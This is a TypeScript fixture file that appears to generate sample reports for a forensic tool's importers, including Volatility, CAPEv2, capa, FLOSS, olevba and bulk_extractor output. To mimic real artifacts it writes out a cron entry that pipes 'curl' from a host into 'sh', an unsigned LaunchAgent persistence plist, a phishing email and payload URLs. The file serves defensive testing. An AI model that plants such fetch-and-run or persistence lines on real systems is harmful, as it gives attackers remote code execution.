// Samples for the tool reports and forensic artifacts. Each record is cut from the shape the importer's
// own test uses (named above it), with invented values. importSamples.ts holds the rule.
import {
  array,
  at,
  csv,
  iso,
  lines,
  pid,
  sample,
  sha,
  user,
  winPath,
  type ImportSample,
  type Row,
  uid,
} from "./importSampleKit.js";

const filetime = (r: Row): string => String((BigInt(at(r).getTime()) + 11_644_473_600_000n) * 10_000n);
const spaced = (r: Row): string => iso(r).slice(0, 19).replace("T", " ");
const ascTime = (r: Row): string => {
  const [weekday, day, month, year, time] = at(r).toUTCString().replace(",", "").split(" ");
  return `${weekday} ${month} ${Number(day)} ${time} ${year}`;
};

const BULK_URL_HEAD = [
  "# BANNER FILE NOT PROVIDED (-b option)",
  "# BULK_EXTRACTOR-Version: 2.0.0",
  "# Feature-Recorder: url",
  "# Filename: /media/test.bin",
  "# Feature-File-Version: 1.1",
  "",
].join("\n");

export const TOOL_SAMPLES: readonly ImportSample[] = [
  // tests/analysis/hindsightImport.test.ts
  sample(
    "hindsight",
    "hindsight.json",
    array((r) => ({
      type: "url",
      timestamp: iso(r),
      url: `http://${r.addr}/reports`,
      title: "Quarterly reports",
      interpretation: "",
      profile: "Default",
      source: "Chrome",
    })),
    { hasHost: false, form: "json" },
  ),
  // tests/analysis/macosImport.test.ts
  sample(
    "macos",
    "unifiedlog.json",
    array((r) => ({
      timestamp: `${spaced(r)}.000000+0000`,
      eventMessage: `Session opened for user ${user(r)} from ${r.addr}`,
      eventType: "logEvent",
      processImagePath: "/usr/sbin/sshd",
      senderImagePath: "/usr/lib/libsystem.dylib",
      subsystem: "com.apple.securityd",
      category: "auth",
      processID: pid(r),
      machineName: r.host,
    })),
    { carries: ["user", "pid"], form: "json" },
  ),
  // tests/analysis/mobileLeappImport.test.ts
  sample(
    "leapp",
    "ileapp Installed Apps.tsv",
    lines(
      (r) => `${spaced(r)}\tSignal\torg.example.app\tinstalled from ${r.addr}`,
      "Timestamp\tApp Name\tBundle ID\tAction\n",
    ),
    { hasHost: false, form: "tsv" },
  ),
  // tests/analysis/diskImageAcquisitionLog.test.ts: one log is one record
  sample("diskimagelog", "ftk.txt", (rows) => ftkLog(rows[0]), {
    hasHost: false,
    hasAddr: false,
    form: "document",
  }),
  // tests/analysis/sandboxImport.test.ts (CAPEv2): one report, one host per row
  sample(
    "sandbox",
    "report.json",
    (rows) =>
      JSON.stringify({
        info: { id: 42, score: 9.2, started: spaced(rows[0]) },
        target: { category: "file", file: { name: "invoice.exe", sha256: sha(rows[0]), type: "PE32" } },
        malscore: 9.2,
        malfamily: "TestFamily",
        signatures: [{ name: "injection_runpe", description: "Injected code", severity: 3 }],
        network: { hosts: rows.map((r) => r.addr), domains: [], http: [] },
        dropped: [],
      }),
    { hasHost: false, form: "document" },
  ),
  // tests/analysis/memoryExportShape.test.ts (Volatility 3 pslist JSON)
  sample(
    "memory",
    "windows.pslist.json",
    array((r) => ({
      __children: [],
      PID: pid(r) + r.minute,
      PPID: 4,
      ImageFileName: `run-${r.addr}.exe`,
      Offset: "0x1",
      Threads: 1,
      Handles: 5,
      SessionId: 1,
      Wow64: false,
      CreateTime: iso(r).replace(".000Z", "+00:00"),
      ExitTime: null,
    })),
    { hasHost: false, carries: ["pid"], form: "json" },
  ),
  // tests/analysis/werImport.test.ts: one report is one record
  sample(
    "wer",
    "Report.wer",
    (rows) =>
      [
        "Version=1",
        "EventType=APPCRASH",
        `EventTime=${filetime(rows[0])}`,
        "ReportType=2",
        "ReportIdentifier=8f1c2b3d-4e5f-6789-abcd-ef0123456789",
        "Sig[0].Name=Application Name",
        "Sig[0].Value=rundll32.exe",
        "Sig[3].Name=Fault Module Name",
        "Sig[3].Value=evil.dll",
        "Sig[6].Name=Exception Code",
        "Sig[6].Value=c0000005",
        `AppPath=${winPath(rows[0])}`,
        `TargetProcessId=${pid(rows[0])}`,
        "",
      ].join("\n"),
    { hasHost: false, hasAddr: false, carries: ["path", "pid"], form: "document" },
  ),
  // tests/analysis/linuxPersistImport.test.ts
  sample(
    "linuxpersist",
    "persist.txt",
    (rows) =>
      rows
        .map(
          (r) =>
            `==> /etc/cron.d/job${uid(r)} <==\n# mtime: ${iso(r)}\n*/5 * * * * root curl http://${r.addr}/a | sh\n`,
        )
        .join("\n"),
    { hasHost: false, form: "document" },
  ),
  // tests/analysis/macosPersistQuarantine.test.ts
  sample(
    "macospersist",
    "mac.txt",
    (rows) =>
      rows
        .map(
          (r) => `==> /Library/LaunchAgents/com.test.job${uid(r)}.plist <==
# mtime: ${iso(r)}
# codesign: unsigned
<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0"><dict>
<key>Label</key><string>com.test.job${uid(r)}</string>
<key>ProgramArguments</key><array><string>/Users/Shared/.a/agent</string><string>${r.addr}</string></array>
<key>RunAtLoad</key><true/>
</dict></plist>
`,
        )
        .join("\n"),
    { hasHost: false, form: "document" },
  ),
  // tests/analysis/emailImport.test.ts: one message is one record; each row is a link in it
  sample(
    "email",
    "phish.eml",
    (rows) =>
      [
        "Return-Path: <bounce@evil.example>",
        "From: Support <service@evil.example>",
        "To: alice@example.com",
        "Subject: Account Locked",
        `Date: ${at(rows[0]).toUTCString().replace("GMT", "+0000")}`,
        "Message-ID: <deadbeef@evil.example>",
        "MIME-Version: 1.0",
        "Content-Type: text/plain; charset=UTF-8",
        "",
        ...rows.map((r) => `Verify at http://${r.addr}/login`),
        "",
      ].join("\n"),
    { hasHost: false, form: "document" },
  ),
  // tests/analysis/theHiveImport.test.ts
  sample(
    "thehive",
    "thehive.json",
    array((r) => ({
      _type: "case",
      _createdAt: at(r).getTime(),
      startDate: at(r).getTime(),
      title: `Beacon to ${r.addr}`,
      description: "test case",
      severity: 3,
      tlp: 2,
      pap: 1,
      tags: ["T1486"],
      assignee: user(r),
    })),
    { hasHost: false, carries: ["user"], form: "json" },
  ),
  // tests/analysis/yaraImport.test.ts
  sample(
    "yara",
    "yara.txt",
    lines((r) => `EvilRule /tmp/${r.addr}/a.bin`),
    {
      hasHost: false,
      timed: false,
      form: "lines",
    },
  ),
  // tests/analysis/bulkExtractorUrlImport.test.ts
  sample(
    "bulkextractorurl",
    "url.txt",
    lines((r) => `${48198832 + uid(r)}\thttp://${r.addr}/path\tcontext`, BULK_URL_HEAD),
    { hasHost: false, timed: false, form: "lines" },
  ),
  // tests/analysis/bulkExtractorCarvedImport.test.ts
  sample(
    "bulkextractorcarved",
    "jpeg_carved.txt",
    lines(
      (r) =>
        `${uid(r)}\tjpeg_carved/000/${r.addr}.jpg\t<fileobject><filename>jpeg_carved/000/${r.addr}.jpg</filename><filesize>1024</filesize><hashdigest type='md5'>${sha(r).slice(0, 22)}${String(uid(r)).padStart(10, "0")}</hashdigest></fileobject>`,
      BULK_URL_HEAD.replace("url", "jpeg_carved"),
    ),
    { hasHost: false, timed: false, carries: ["hash"], form: "lines" },
  ),
  // tests/analysis/flossResultImport.test.ts
  sample(
    "flossresult",
    "floss.json",
    (rows) =>
      JSON.stringify({
        metadata: {
          file_path: "/samples/run.exe",
          md5: "5e8ff9bf55ba3508199d22e984129be6",
          sha256: sha(rows[0]),
          version: "v2.2.0",
          imagebase: 4194304,
          min_length: 4,
          runtime: { total: 1.2 },
        },
        strings: {
          decoded_strings: rows.map((r) => ({
            address: uid(r),
            address_type: "absolute",
            string: `http://${r.addr}/c2`,
            encoding: "ASCII",
            decoded_at: 4199118,
            decoding_routine: 4198722,
          })),
          stack_strings: [],
          tight_strings: [],
          language_strings: [],
          language_strings_missed: [],
          static_strings: [],
        },
        analysis: {},
      }),
    { hasHost: false, timed: false, form: "document" },
  ),
  // tests/analysis/capaResultImport.test.ts: one sample, one rule per row
  sample(
    "caparesult",
    "capa.json",
    (rows) =>
      JSON.stringify({
        meta: {
          timestamp: iso(rows[0]),
          version: "9.4.0",
          argv: ["-j", "sample.dll"],
          sample: {
            md5: "7a450304b58917290f54ffbdccb095b6",
            sha1: "da39a3ee5e6b4b0d3255bfef95601890afd80709",
            sha256: sha(rows[0]),
            path: "samples/s.dll",
          },
          flavor: "static",
          analysis: { format: "dotnet", arch: "amd64", os: "any", extractor: "DnfileFeatureExtractor" },
        },
        rules: Object.fromEntries(
          rows.map((r) => [
            `connect to ${r.addr}`,
            {
              meta: {
                name: `connect to ${r.addr}`,
                namespace: "communication",
                scopes: { static: "function" },
              },
              source: "rule:\n",
              matches: [
                [
                  { type: "dn token", value: uid(r) },
                  { success: true, children: [], locations: [] },
                ],
              ],
            },
          ]),
        ),
      }),
    { hasHost: false, timed: false, form: "document" },
  ),
  // tests/analysis/olevbaResultImport.test.ts
  sample(
    "olevbaresult",
    "olevba.json",
    (rows) =>
      JSON.stringify([
        { type: "MetaInformation", script_name: "olevba", version: "0.60.2" },
        ...rows.map((r) => ({
          type: "OLE",
          file: `doc-${uid(r)}.doc`,
          json_conversion_successful: true,
          macros: [],
          analysis: [
            { type: "AutoExec", keyword: "AutoOpen", description: "Runs when the document is opened" },
            { type: "IOC", keyword: `http://${r.addr}/payload.exe`, description: "URL" },
          ],
        })),
      ]),
    { hasHost: false, timed: false, form: "json" },
  ),
  // tests/analysis/sqliteRowStateImport.test.ts
  sample(
    "sqliterowstate",
    "sqlite.csv",
    csv(
      "File Source,Version,Page Version,Cell Source,Page Number,Location,Operation,File Offset,Row ID,body",
      (r) => [
        "DATABASE",
        "0",
        "0",
        "B-Tree",
        "3",
        "0",
        "Added",
        String(uid(r)),
        String(uid(r)),
        `sent to ${r.addr}`,
      ],
    ),
    { hasHost: false, timed: false, form: "csv" },
  ),
  // tests/analysis/mobsfPermissionImport.test.ts: one report is one record
  sample(
    "mobsfpermission",
    "mobsf.json",
    (rows) =>
      JSON.stringify({
        version: "4.5.0",
        file_name: "sample.apk",
        app_name: "Sample App",
        package_name: "com.example.sample",
        md5: "d41d8cd98f00b204e9800998ecf8427e",
        sha256: sha(rows[0]),
        apkid: {},
        permissions: {
          "android.permission.CAMERA": { status: "dangerous", info: "take pictures", description: "Camera." },
        },
      }),
    { hasHost: false, hasAddr: false, timed: false, carries: ["hash"], form: "document" },
  ),
  // tests/analysis/macFsEventImport.test.ts
  sample(
    "macfsevent",
    "All_FSEVENTS.tsv",
    lines(
      (r) =>
        [
          String(uid(r)),
          "789",
          "501",
          `Users/alice/Desktop/${r.addr}.exe`,
          "FileEvent;",
          "Created;",
          iso(r).slice(0, 10).replaceAll("-", "."),
          "/mnt/image/.fseventsd/0000000012345678",
          iso(r),
        ].join("\t"),
      "id\tnode_id\tfs_uid\tfullpath\ttype\tflags\tapprox_dates_plus_minus_one_day\tsource\tsource_modified_time\n",
    ),
    { hasHost: false, form: "tsv" },
  ),
  // tests/analysis/macSpotlightUsageImport.test.ts
  sample(
    "macspotlightusage",
    "spotlight.csv",
    csv(
      "ID,Parent_ID,Date_Updated,kMDItemDisplayName,_kMDItemFileName,kMDItemUseCount,kMDItemLastUsedDate,kMDItemUsedDates,kMDItemDownloadedDate,kMDItemWhereFroms",
      (r) => [
        String(uid(r)),
        "42",
        iso(r),
        "payload.exe",
        "payload.exe",
        "3",
        iso(r),
        "",
        "",
        `http://${r.addr}/payload.exe`,
      ],
    ),
    { hasHost: false, form: "csv" },
  ),
];

function ftkLog(r: Row): string {
  const md5 = "aabbccddeeff00112233445566778899";
  return [
    "Created By AccessData(r) FTK(r) Imager 4.7.1",
    "",
    "Case Information:",
    "Case Number:",
    "Evidence Number:",
    "Examiner: J. Analyst",
    "",
    "--------------------------------------------------------------------",
    "",
    "Image Information:",
    `Acquisition started: ${ascTime(r)}`,
    `Acquisition finished: ${ascTime(r)}`,
    "",
    "Computed Hashes:",
    `MD5 checksum: ${md5}`,
    "",
    "Image Verification Results:",
    `Verification started: ${ascTime(r)}`,
    `Verification finished: ${ascTime(r)}`,
    `MD5 checksum: ${md5} : verified`,
    "",
  ].join("\n");
}
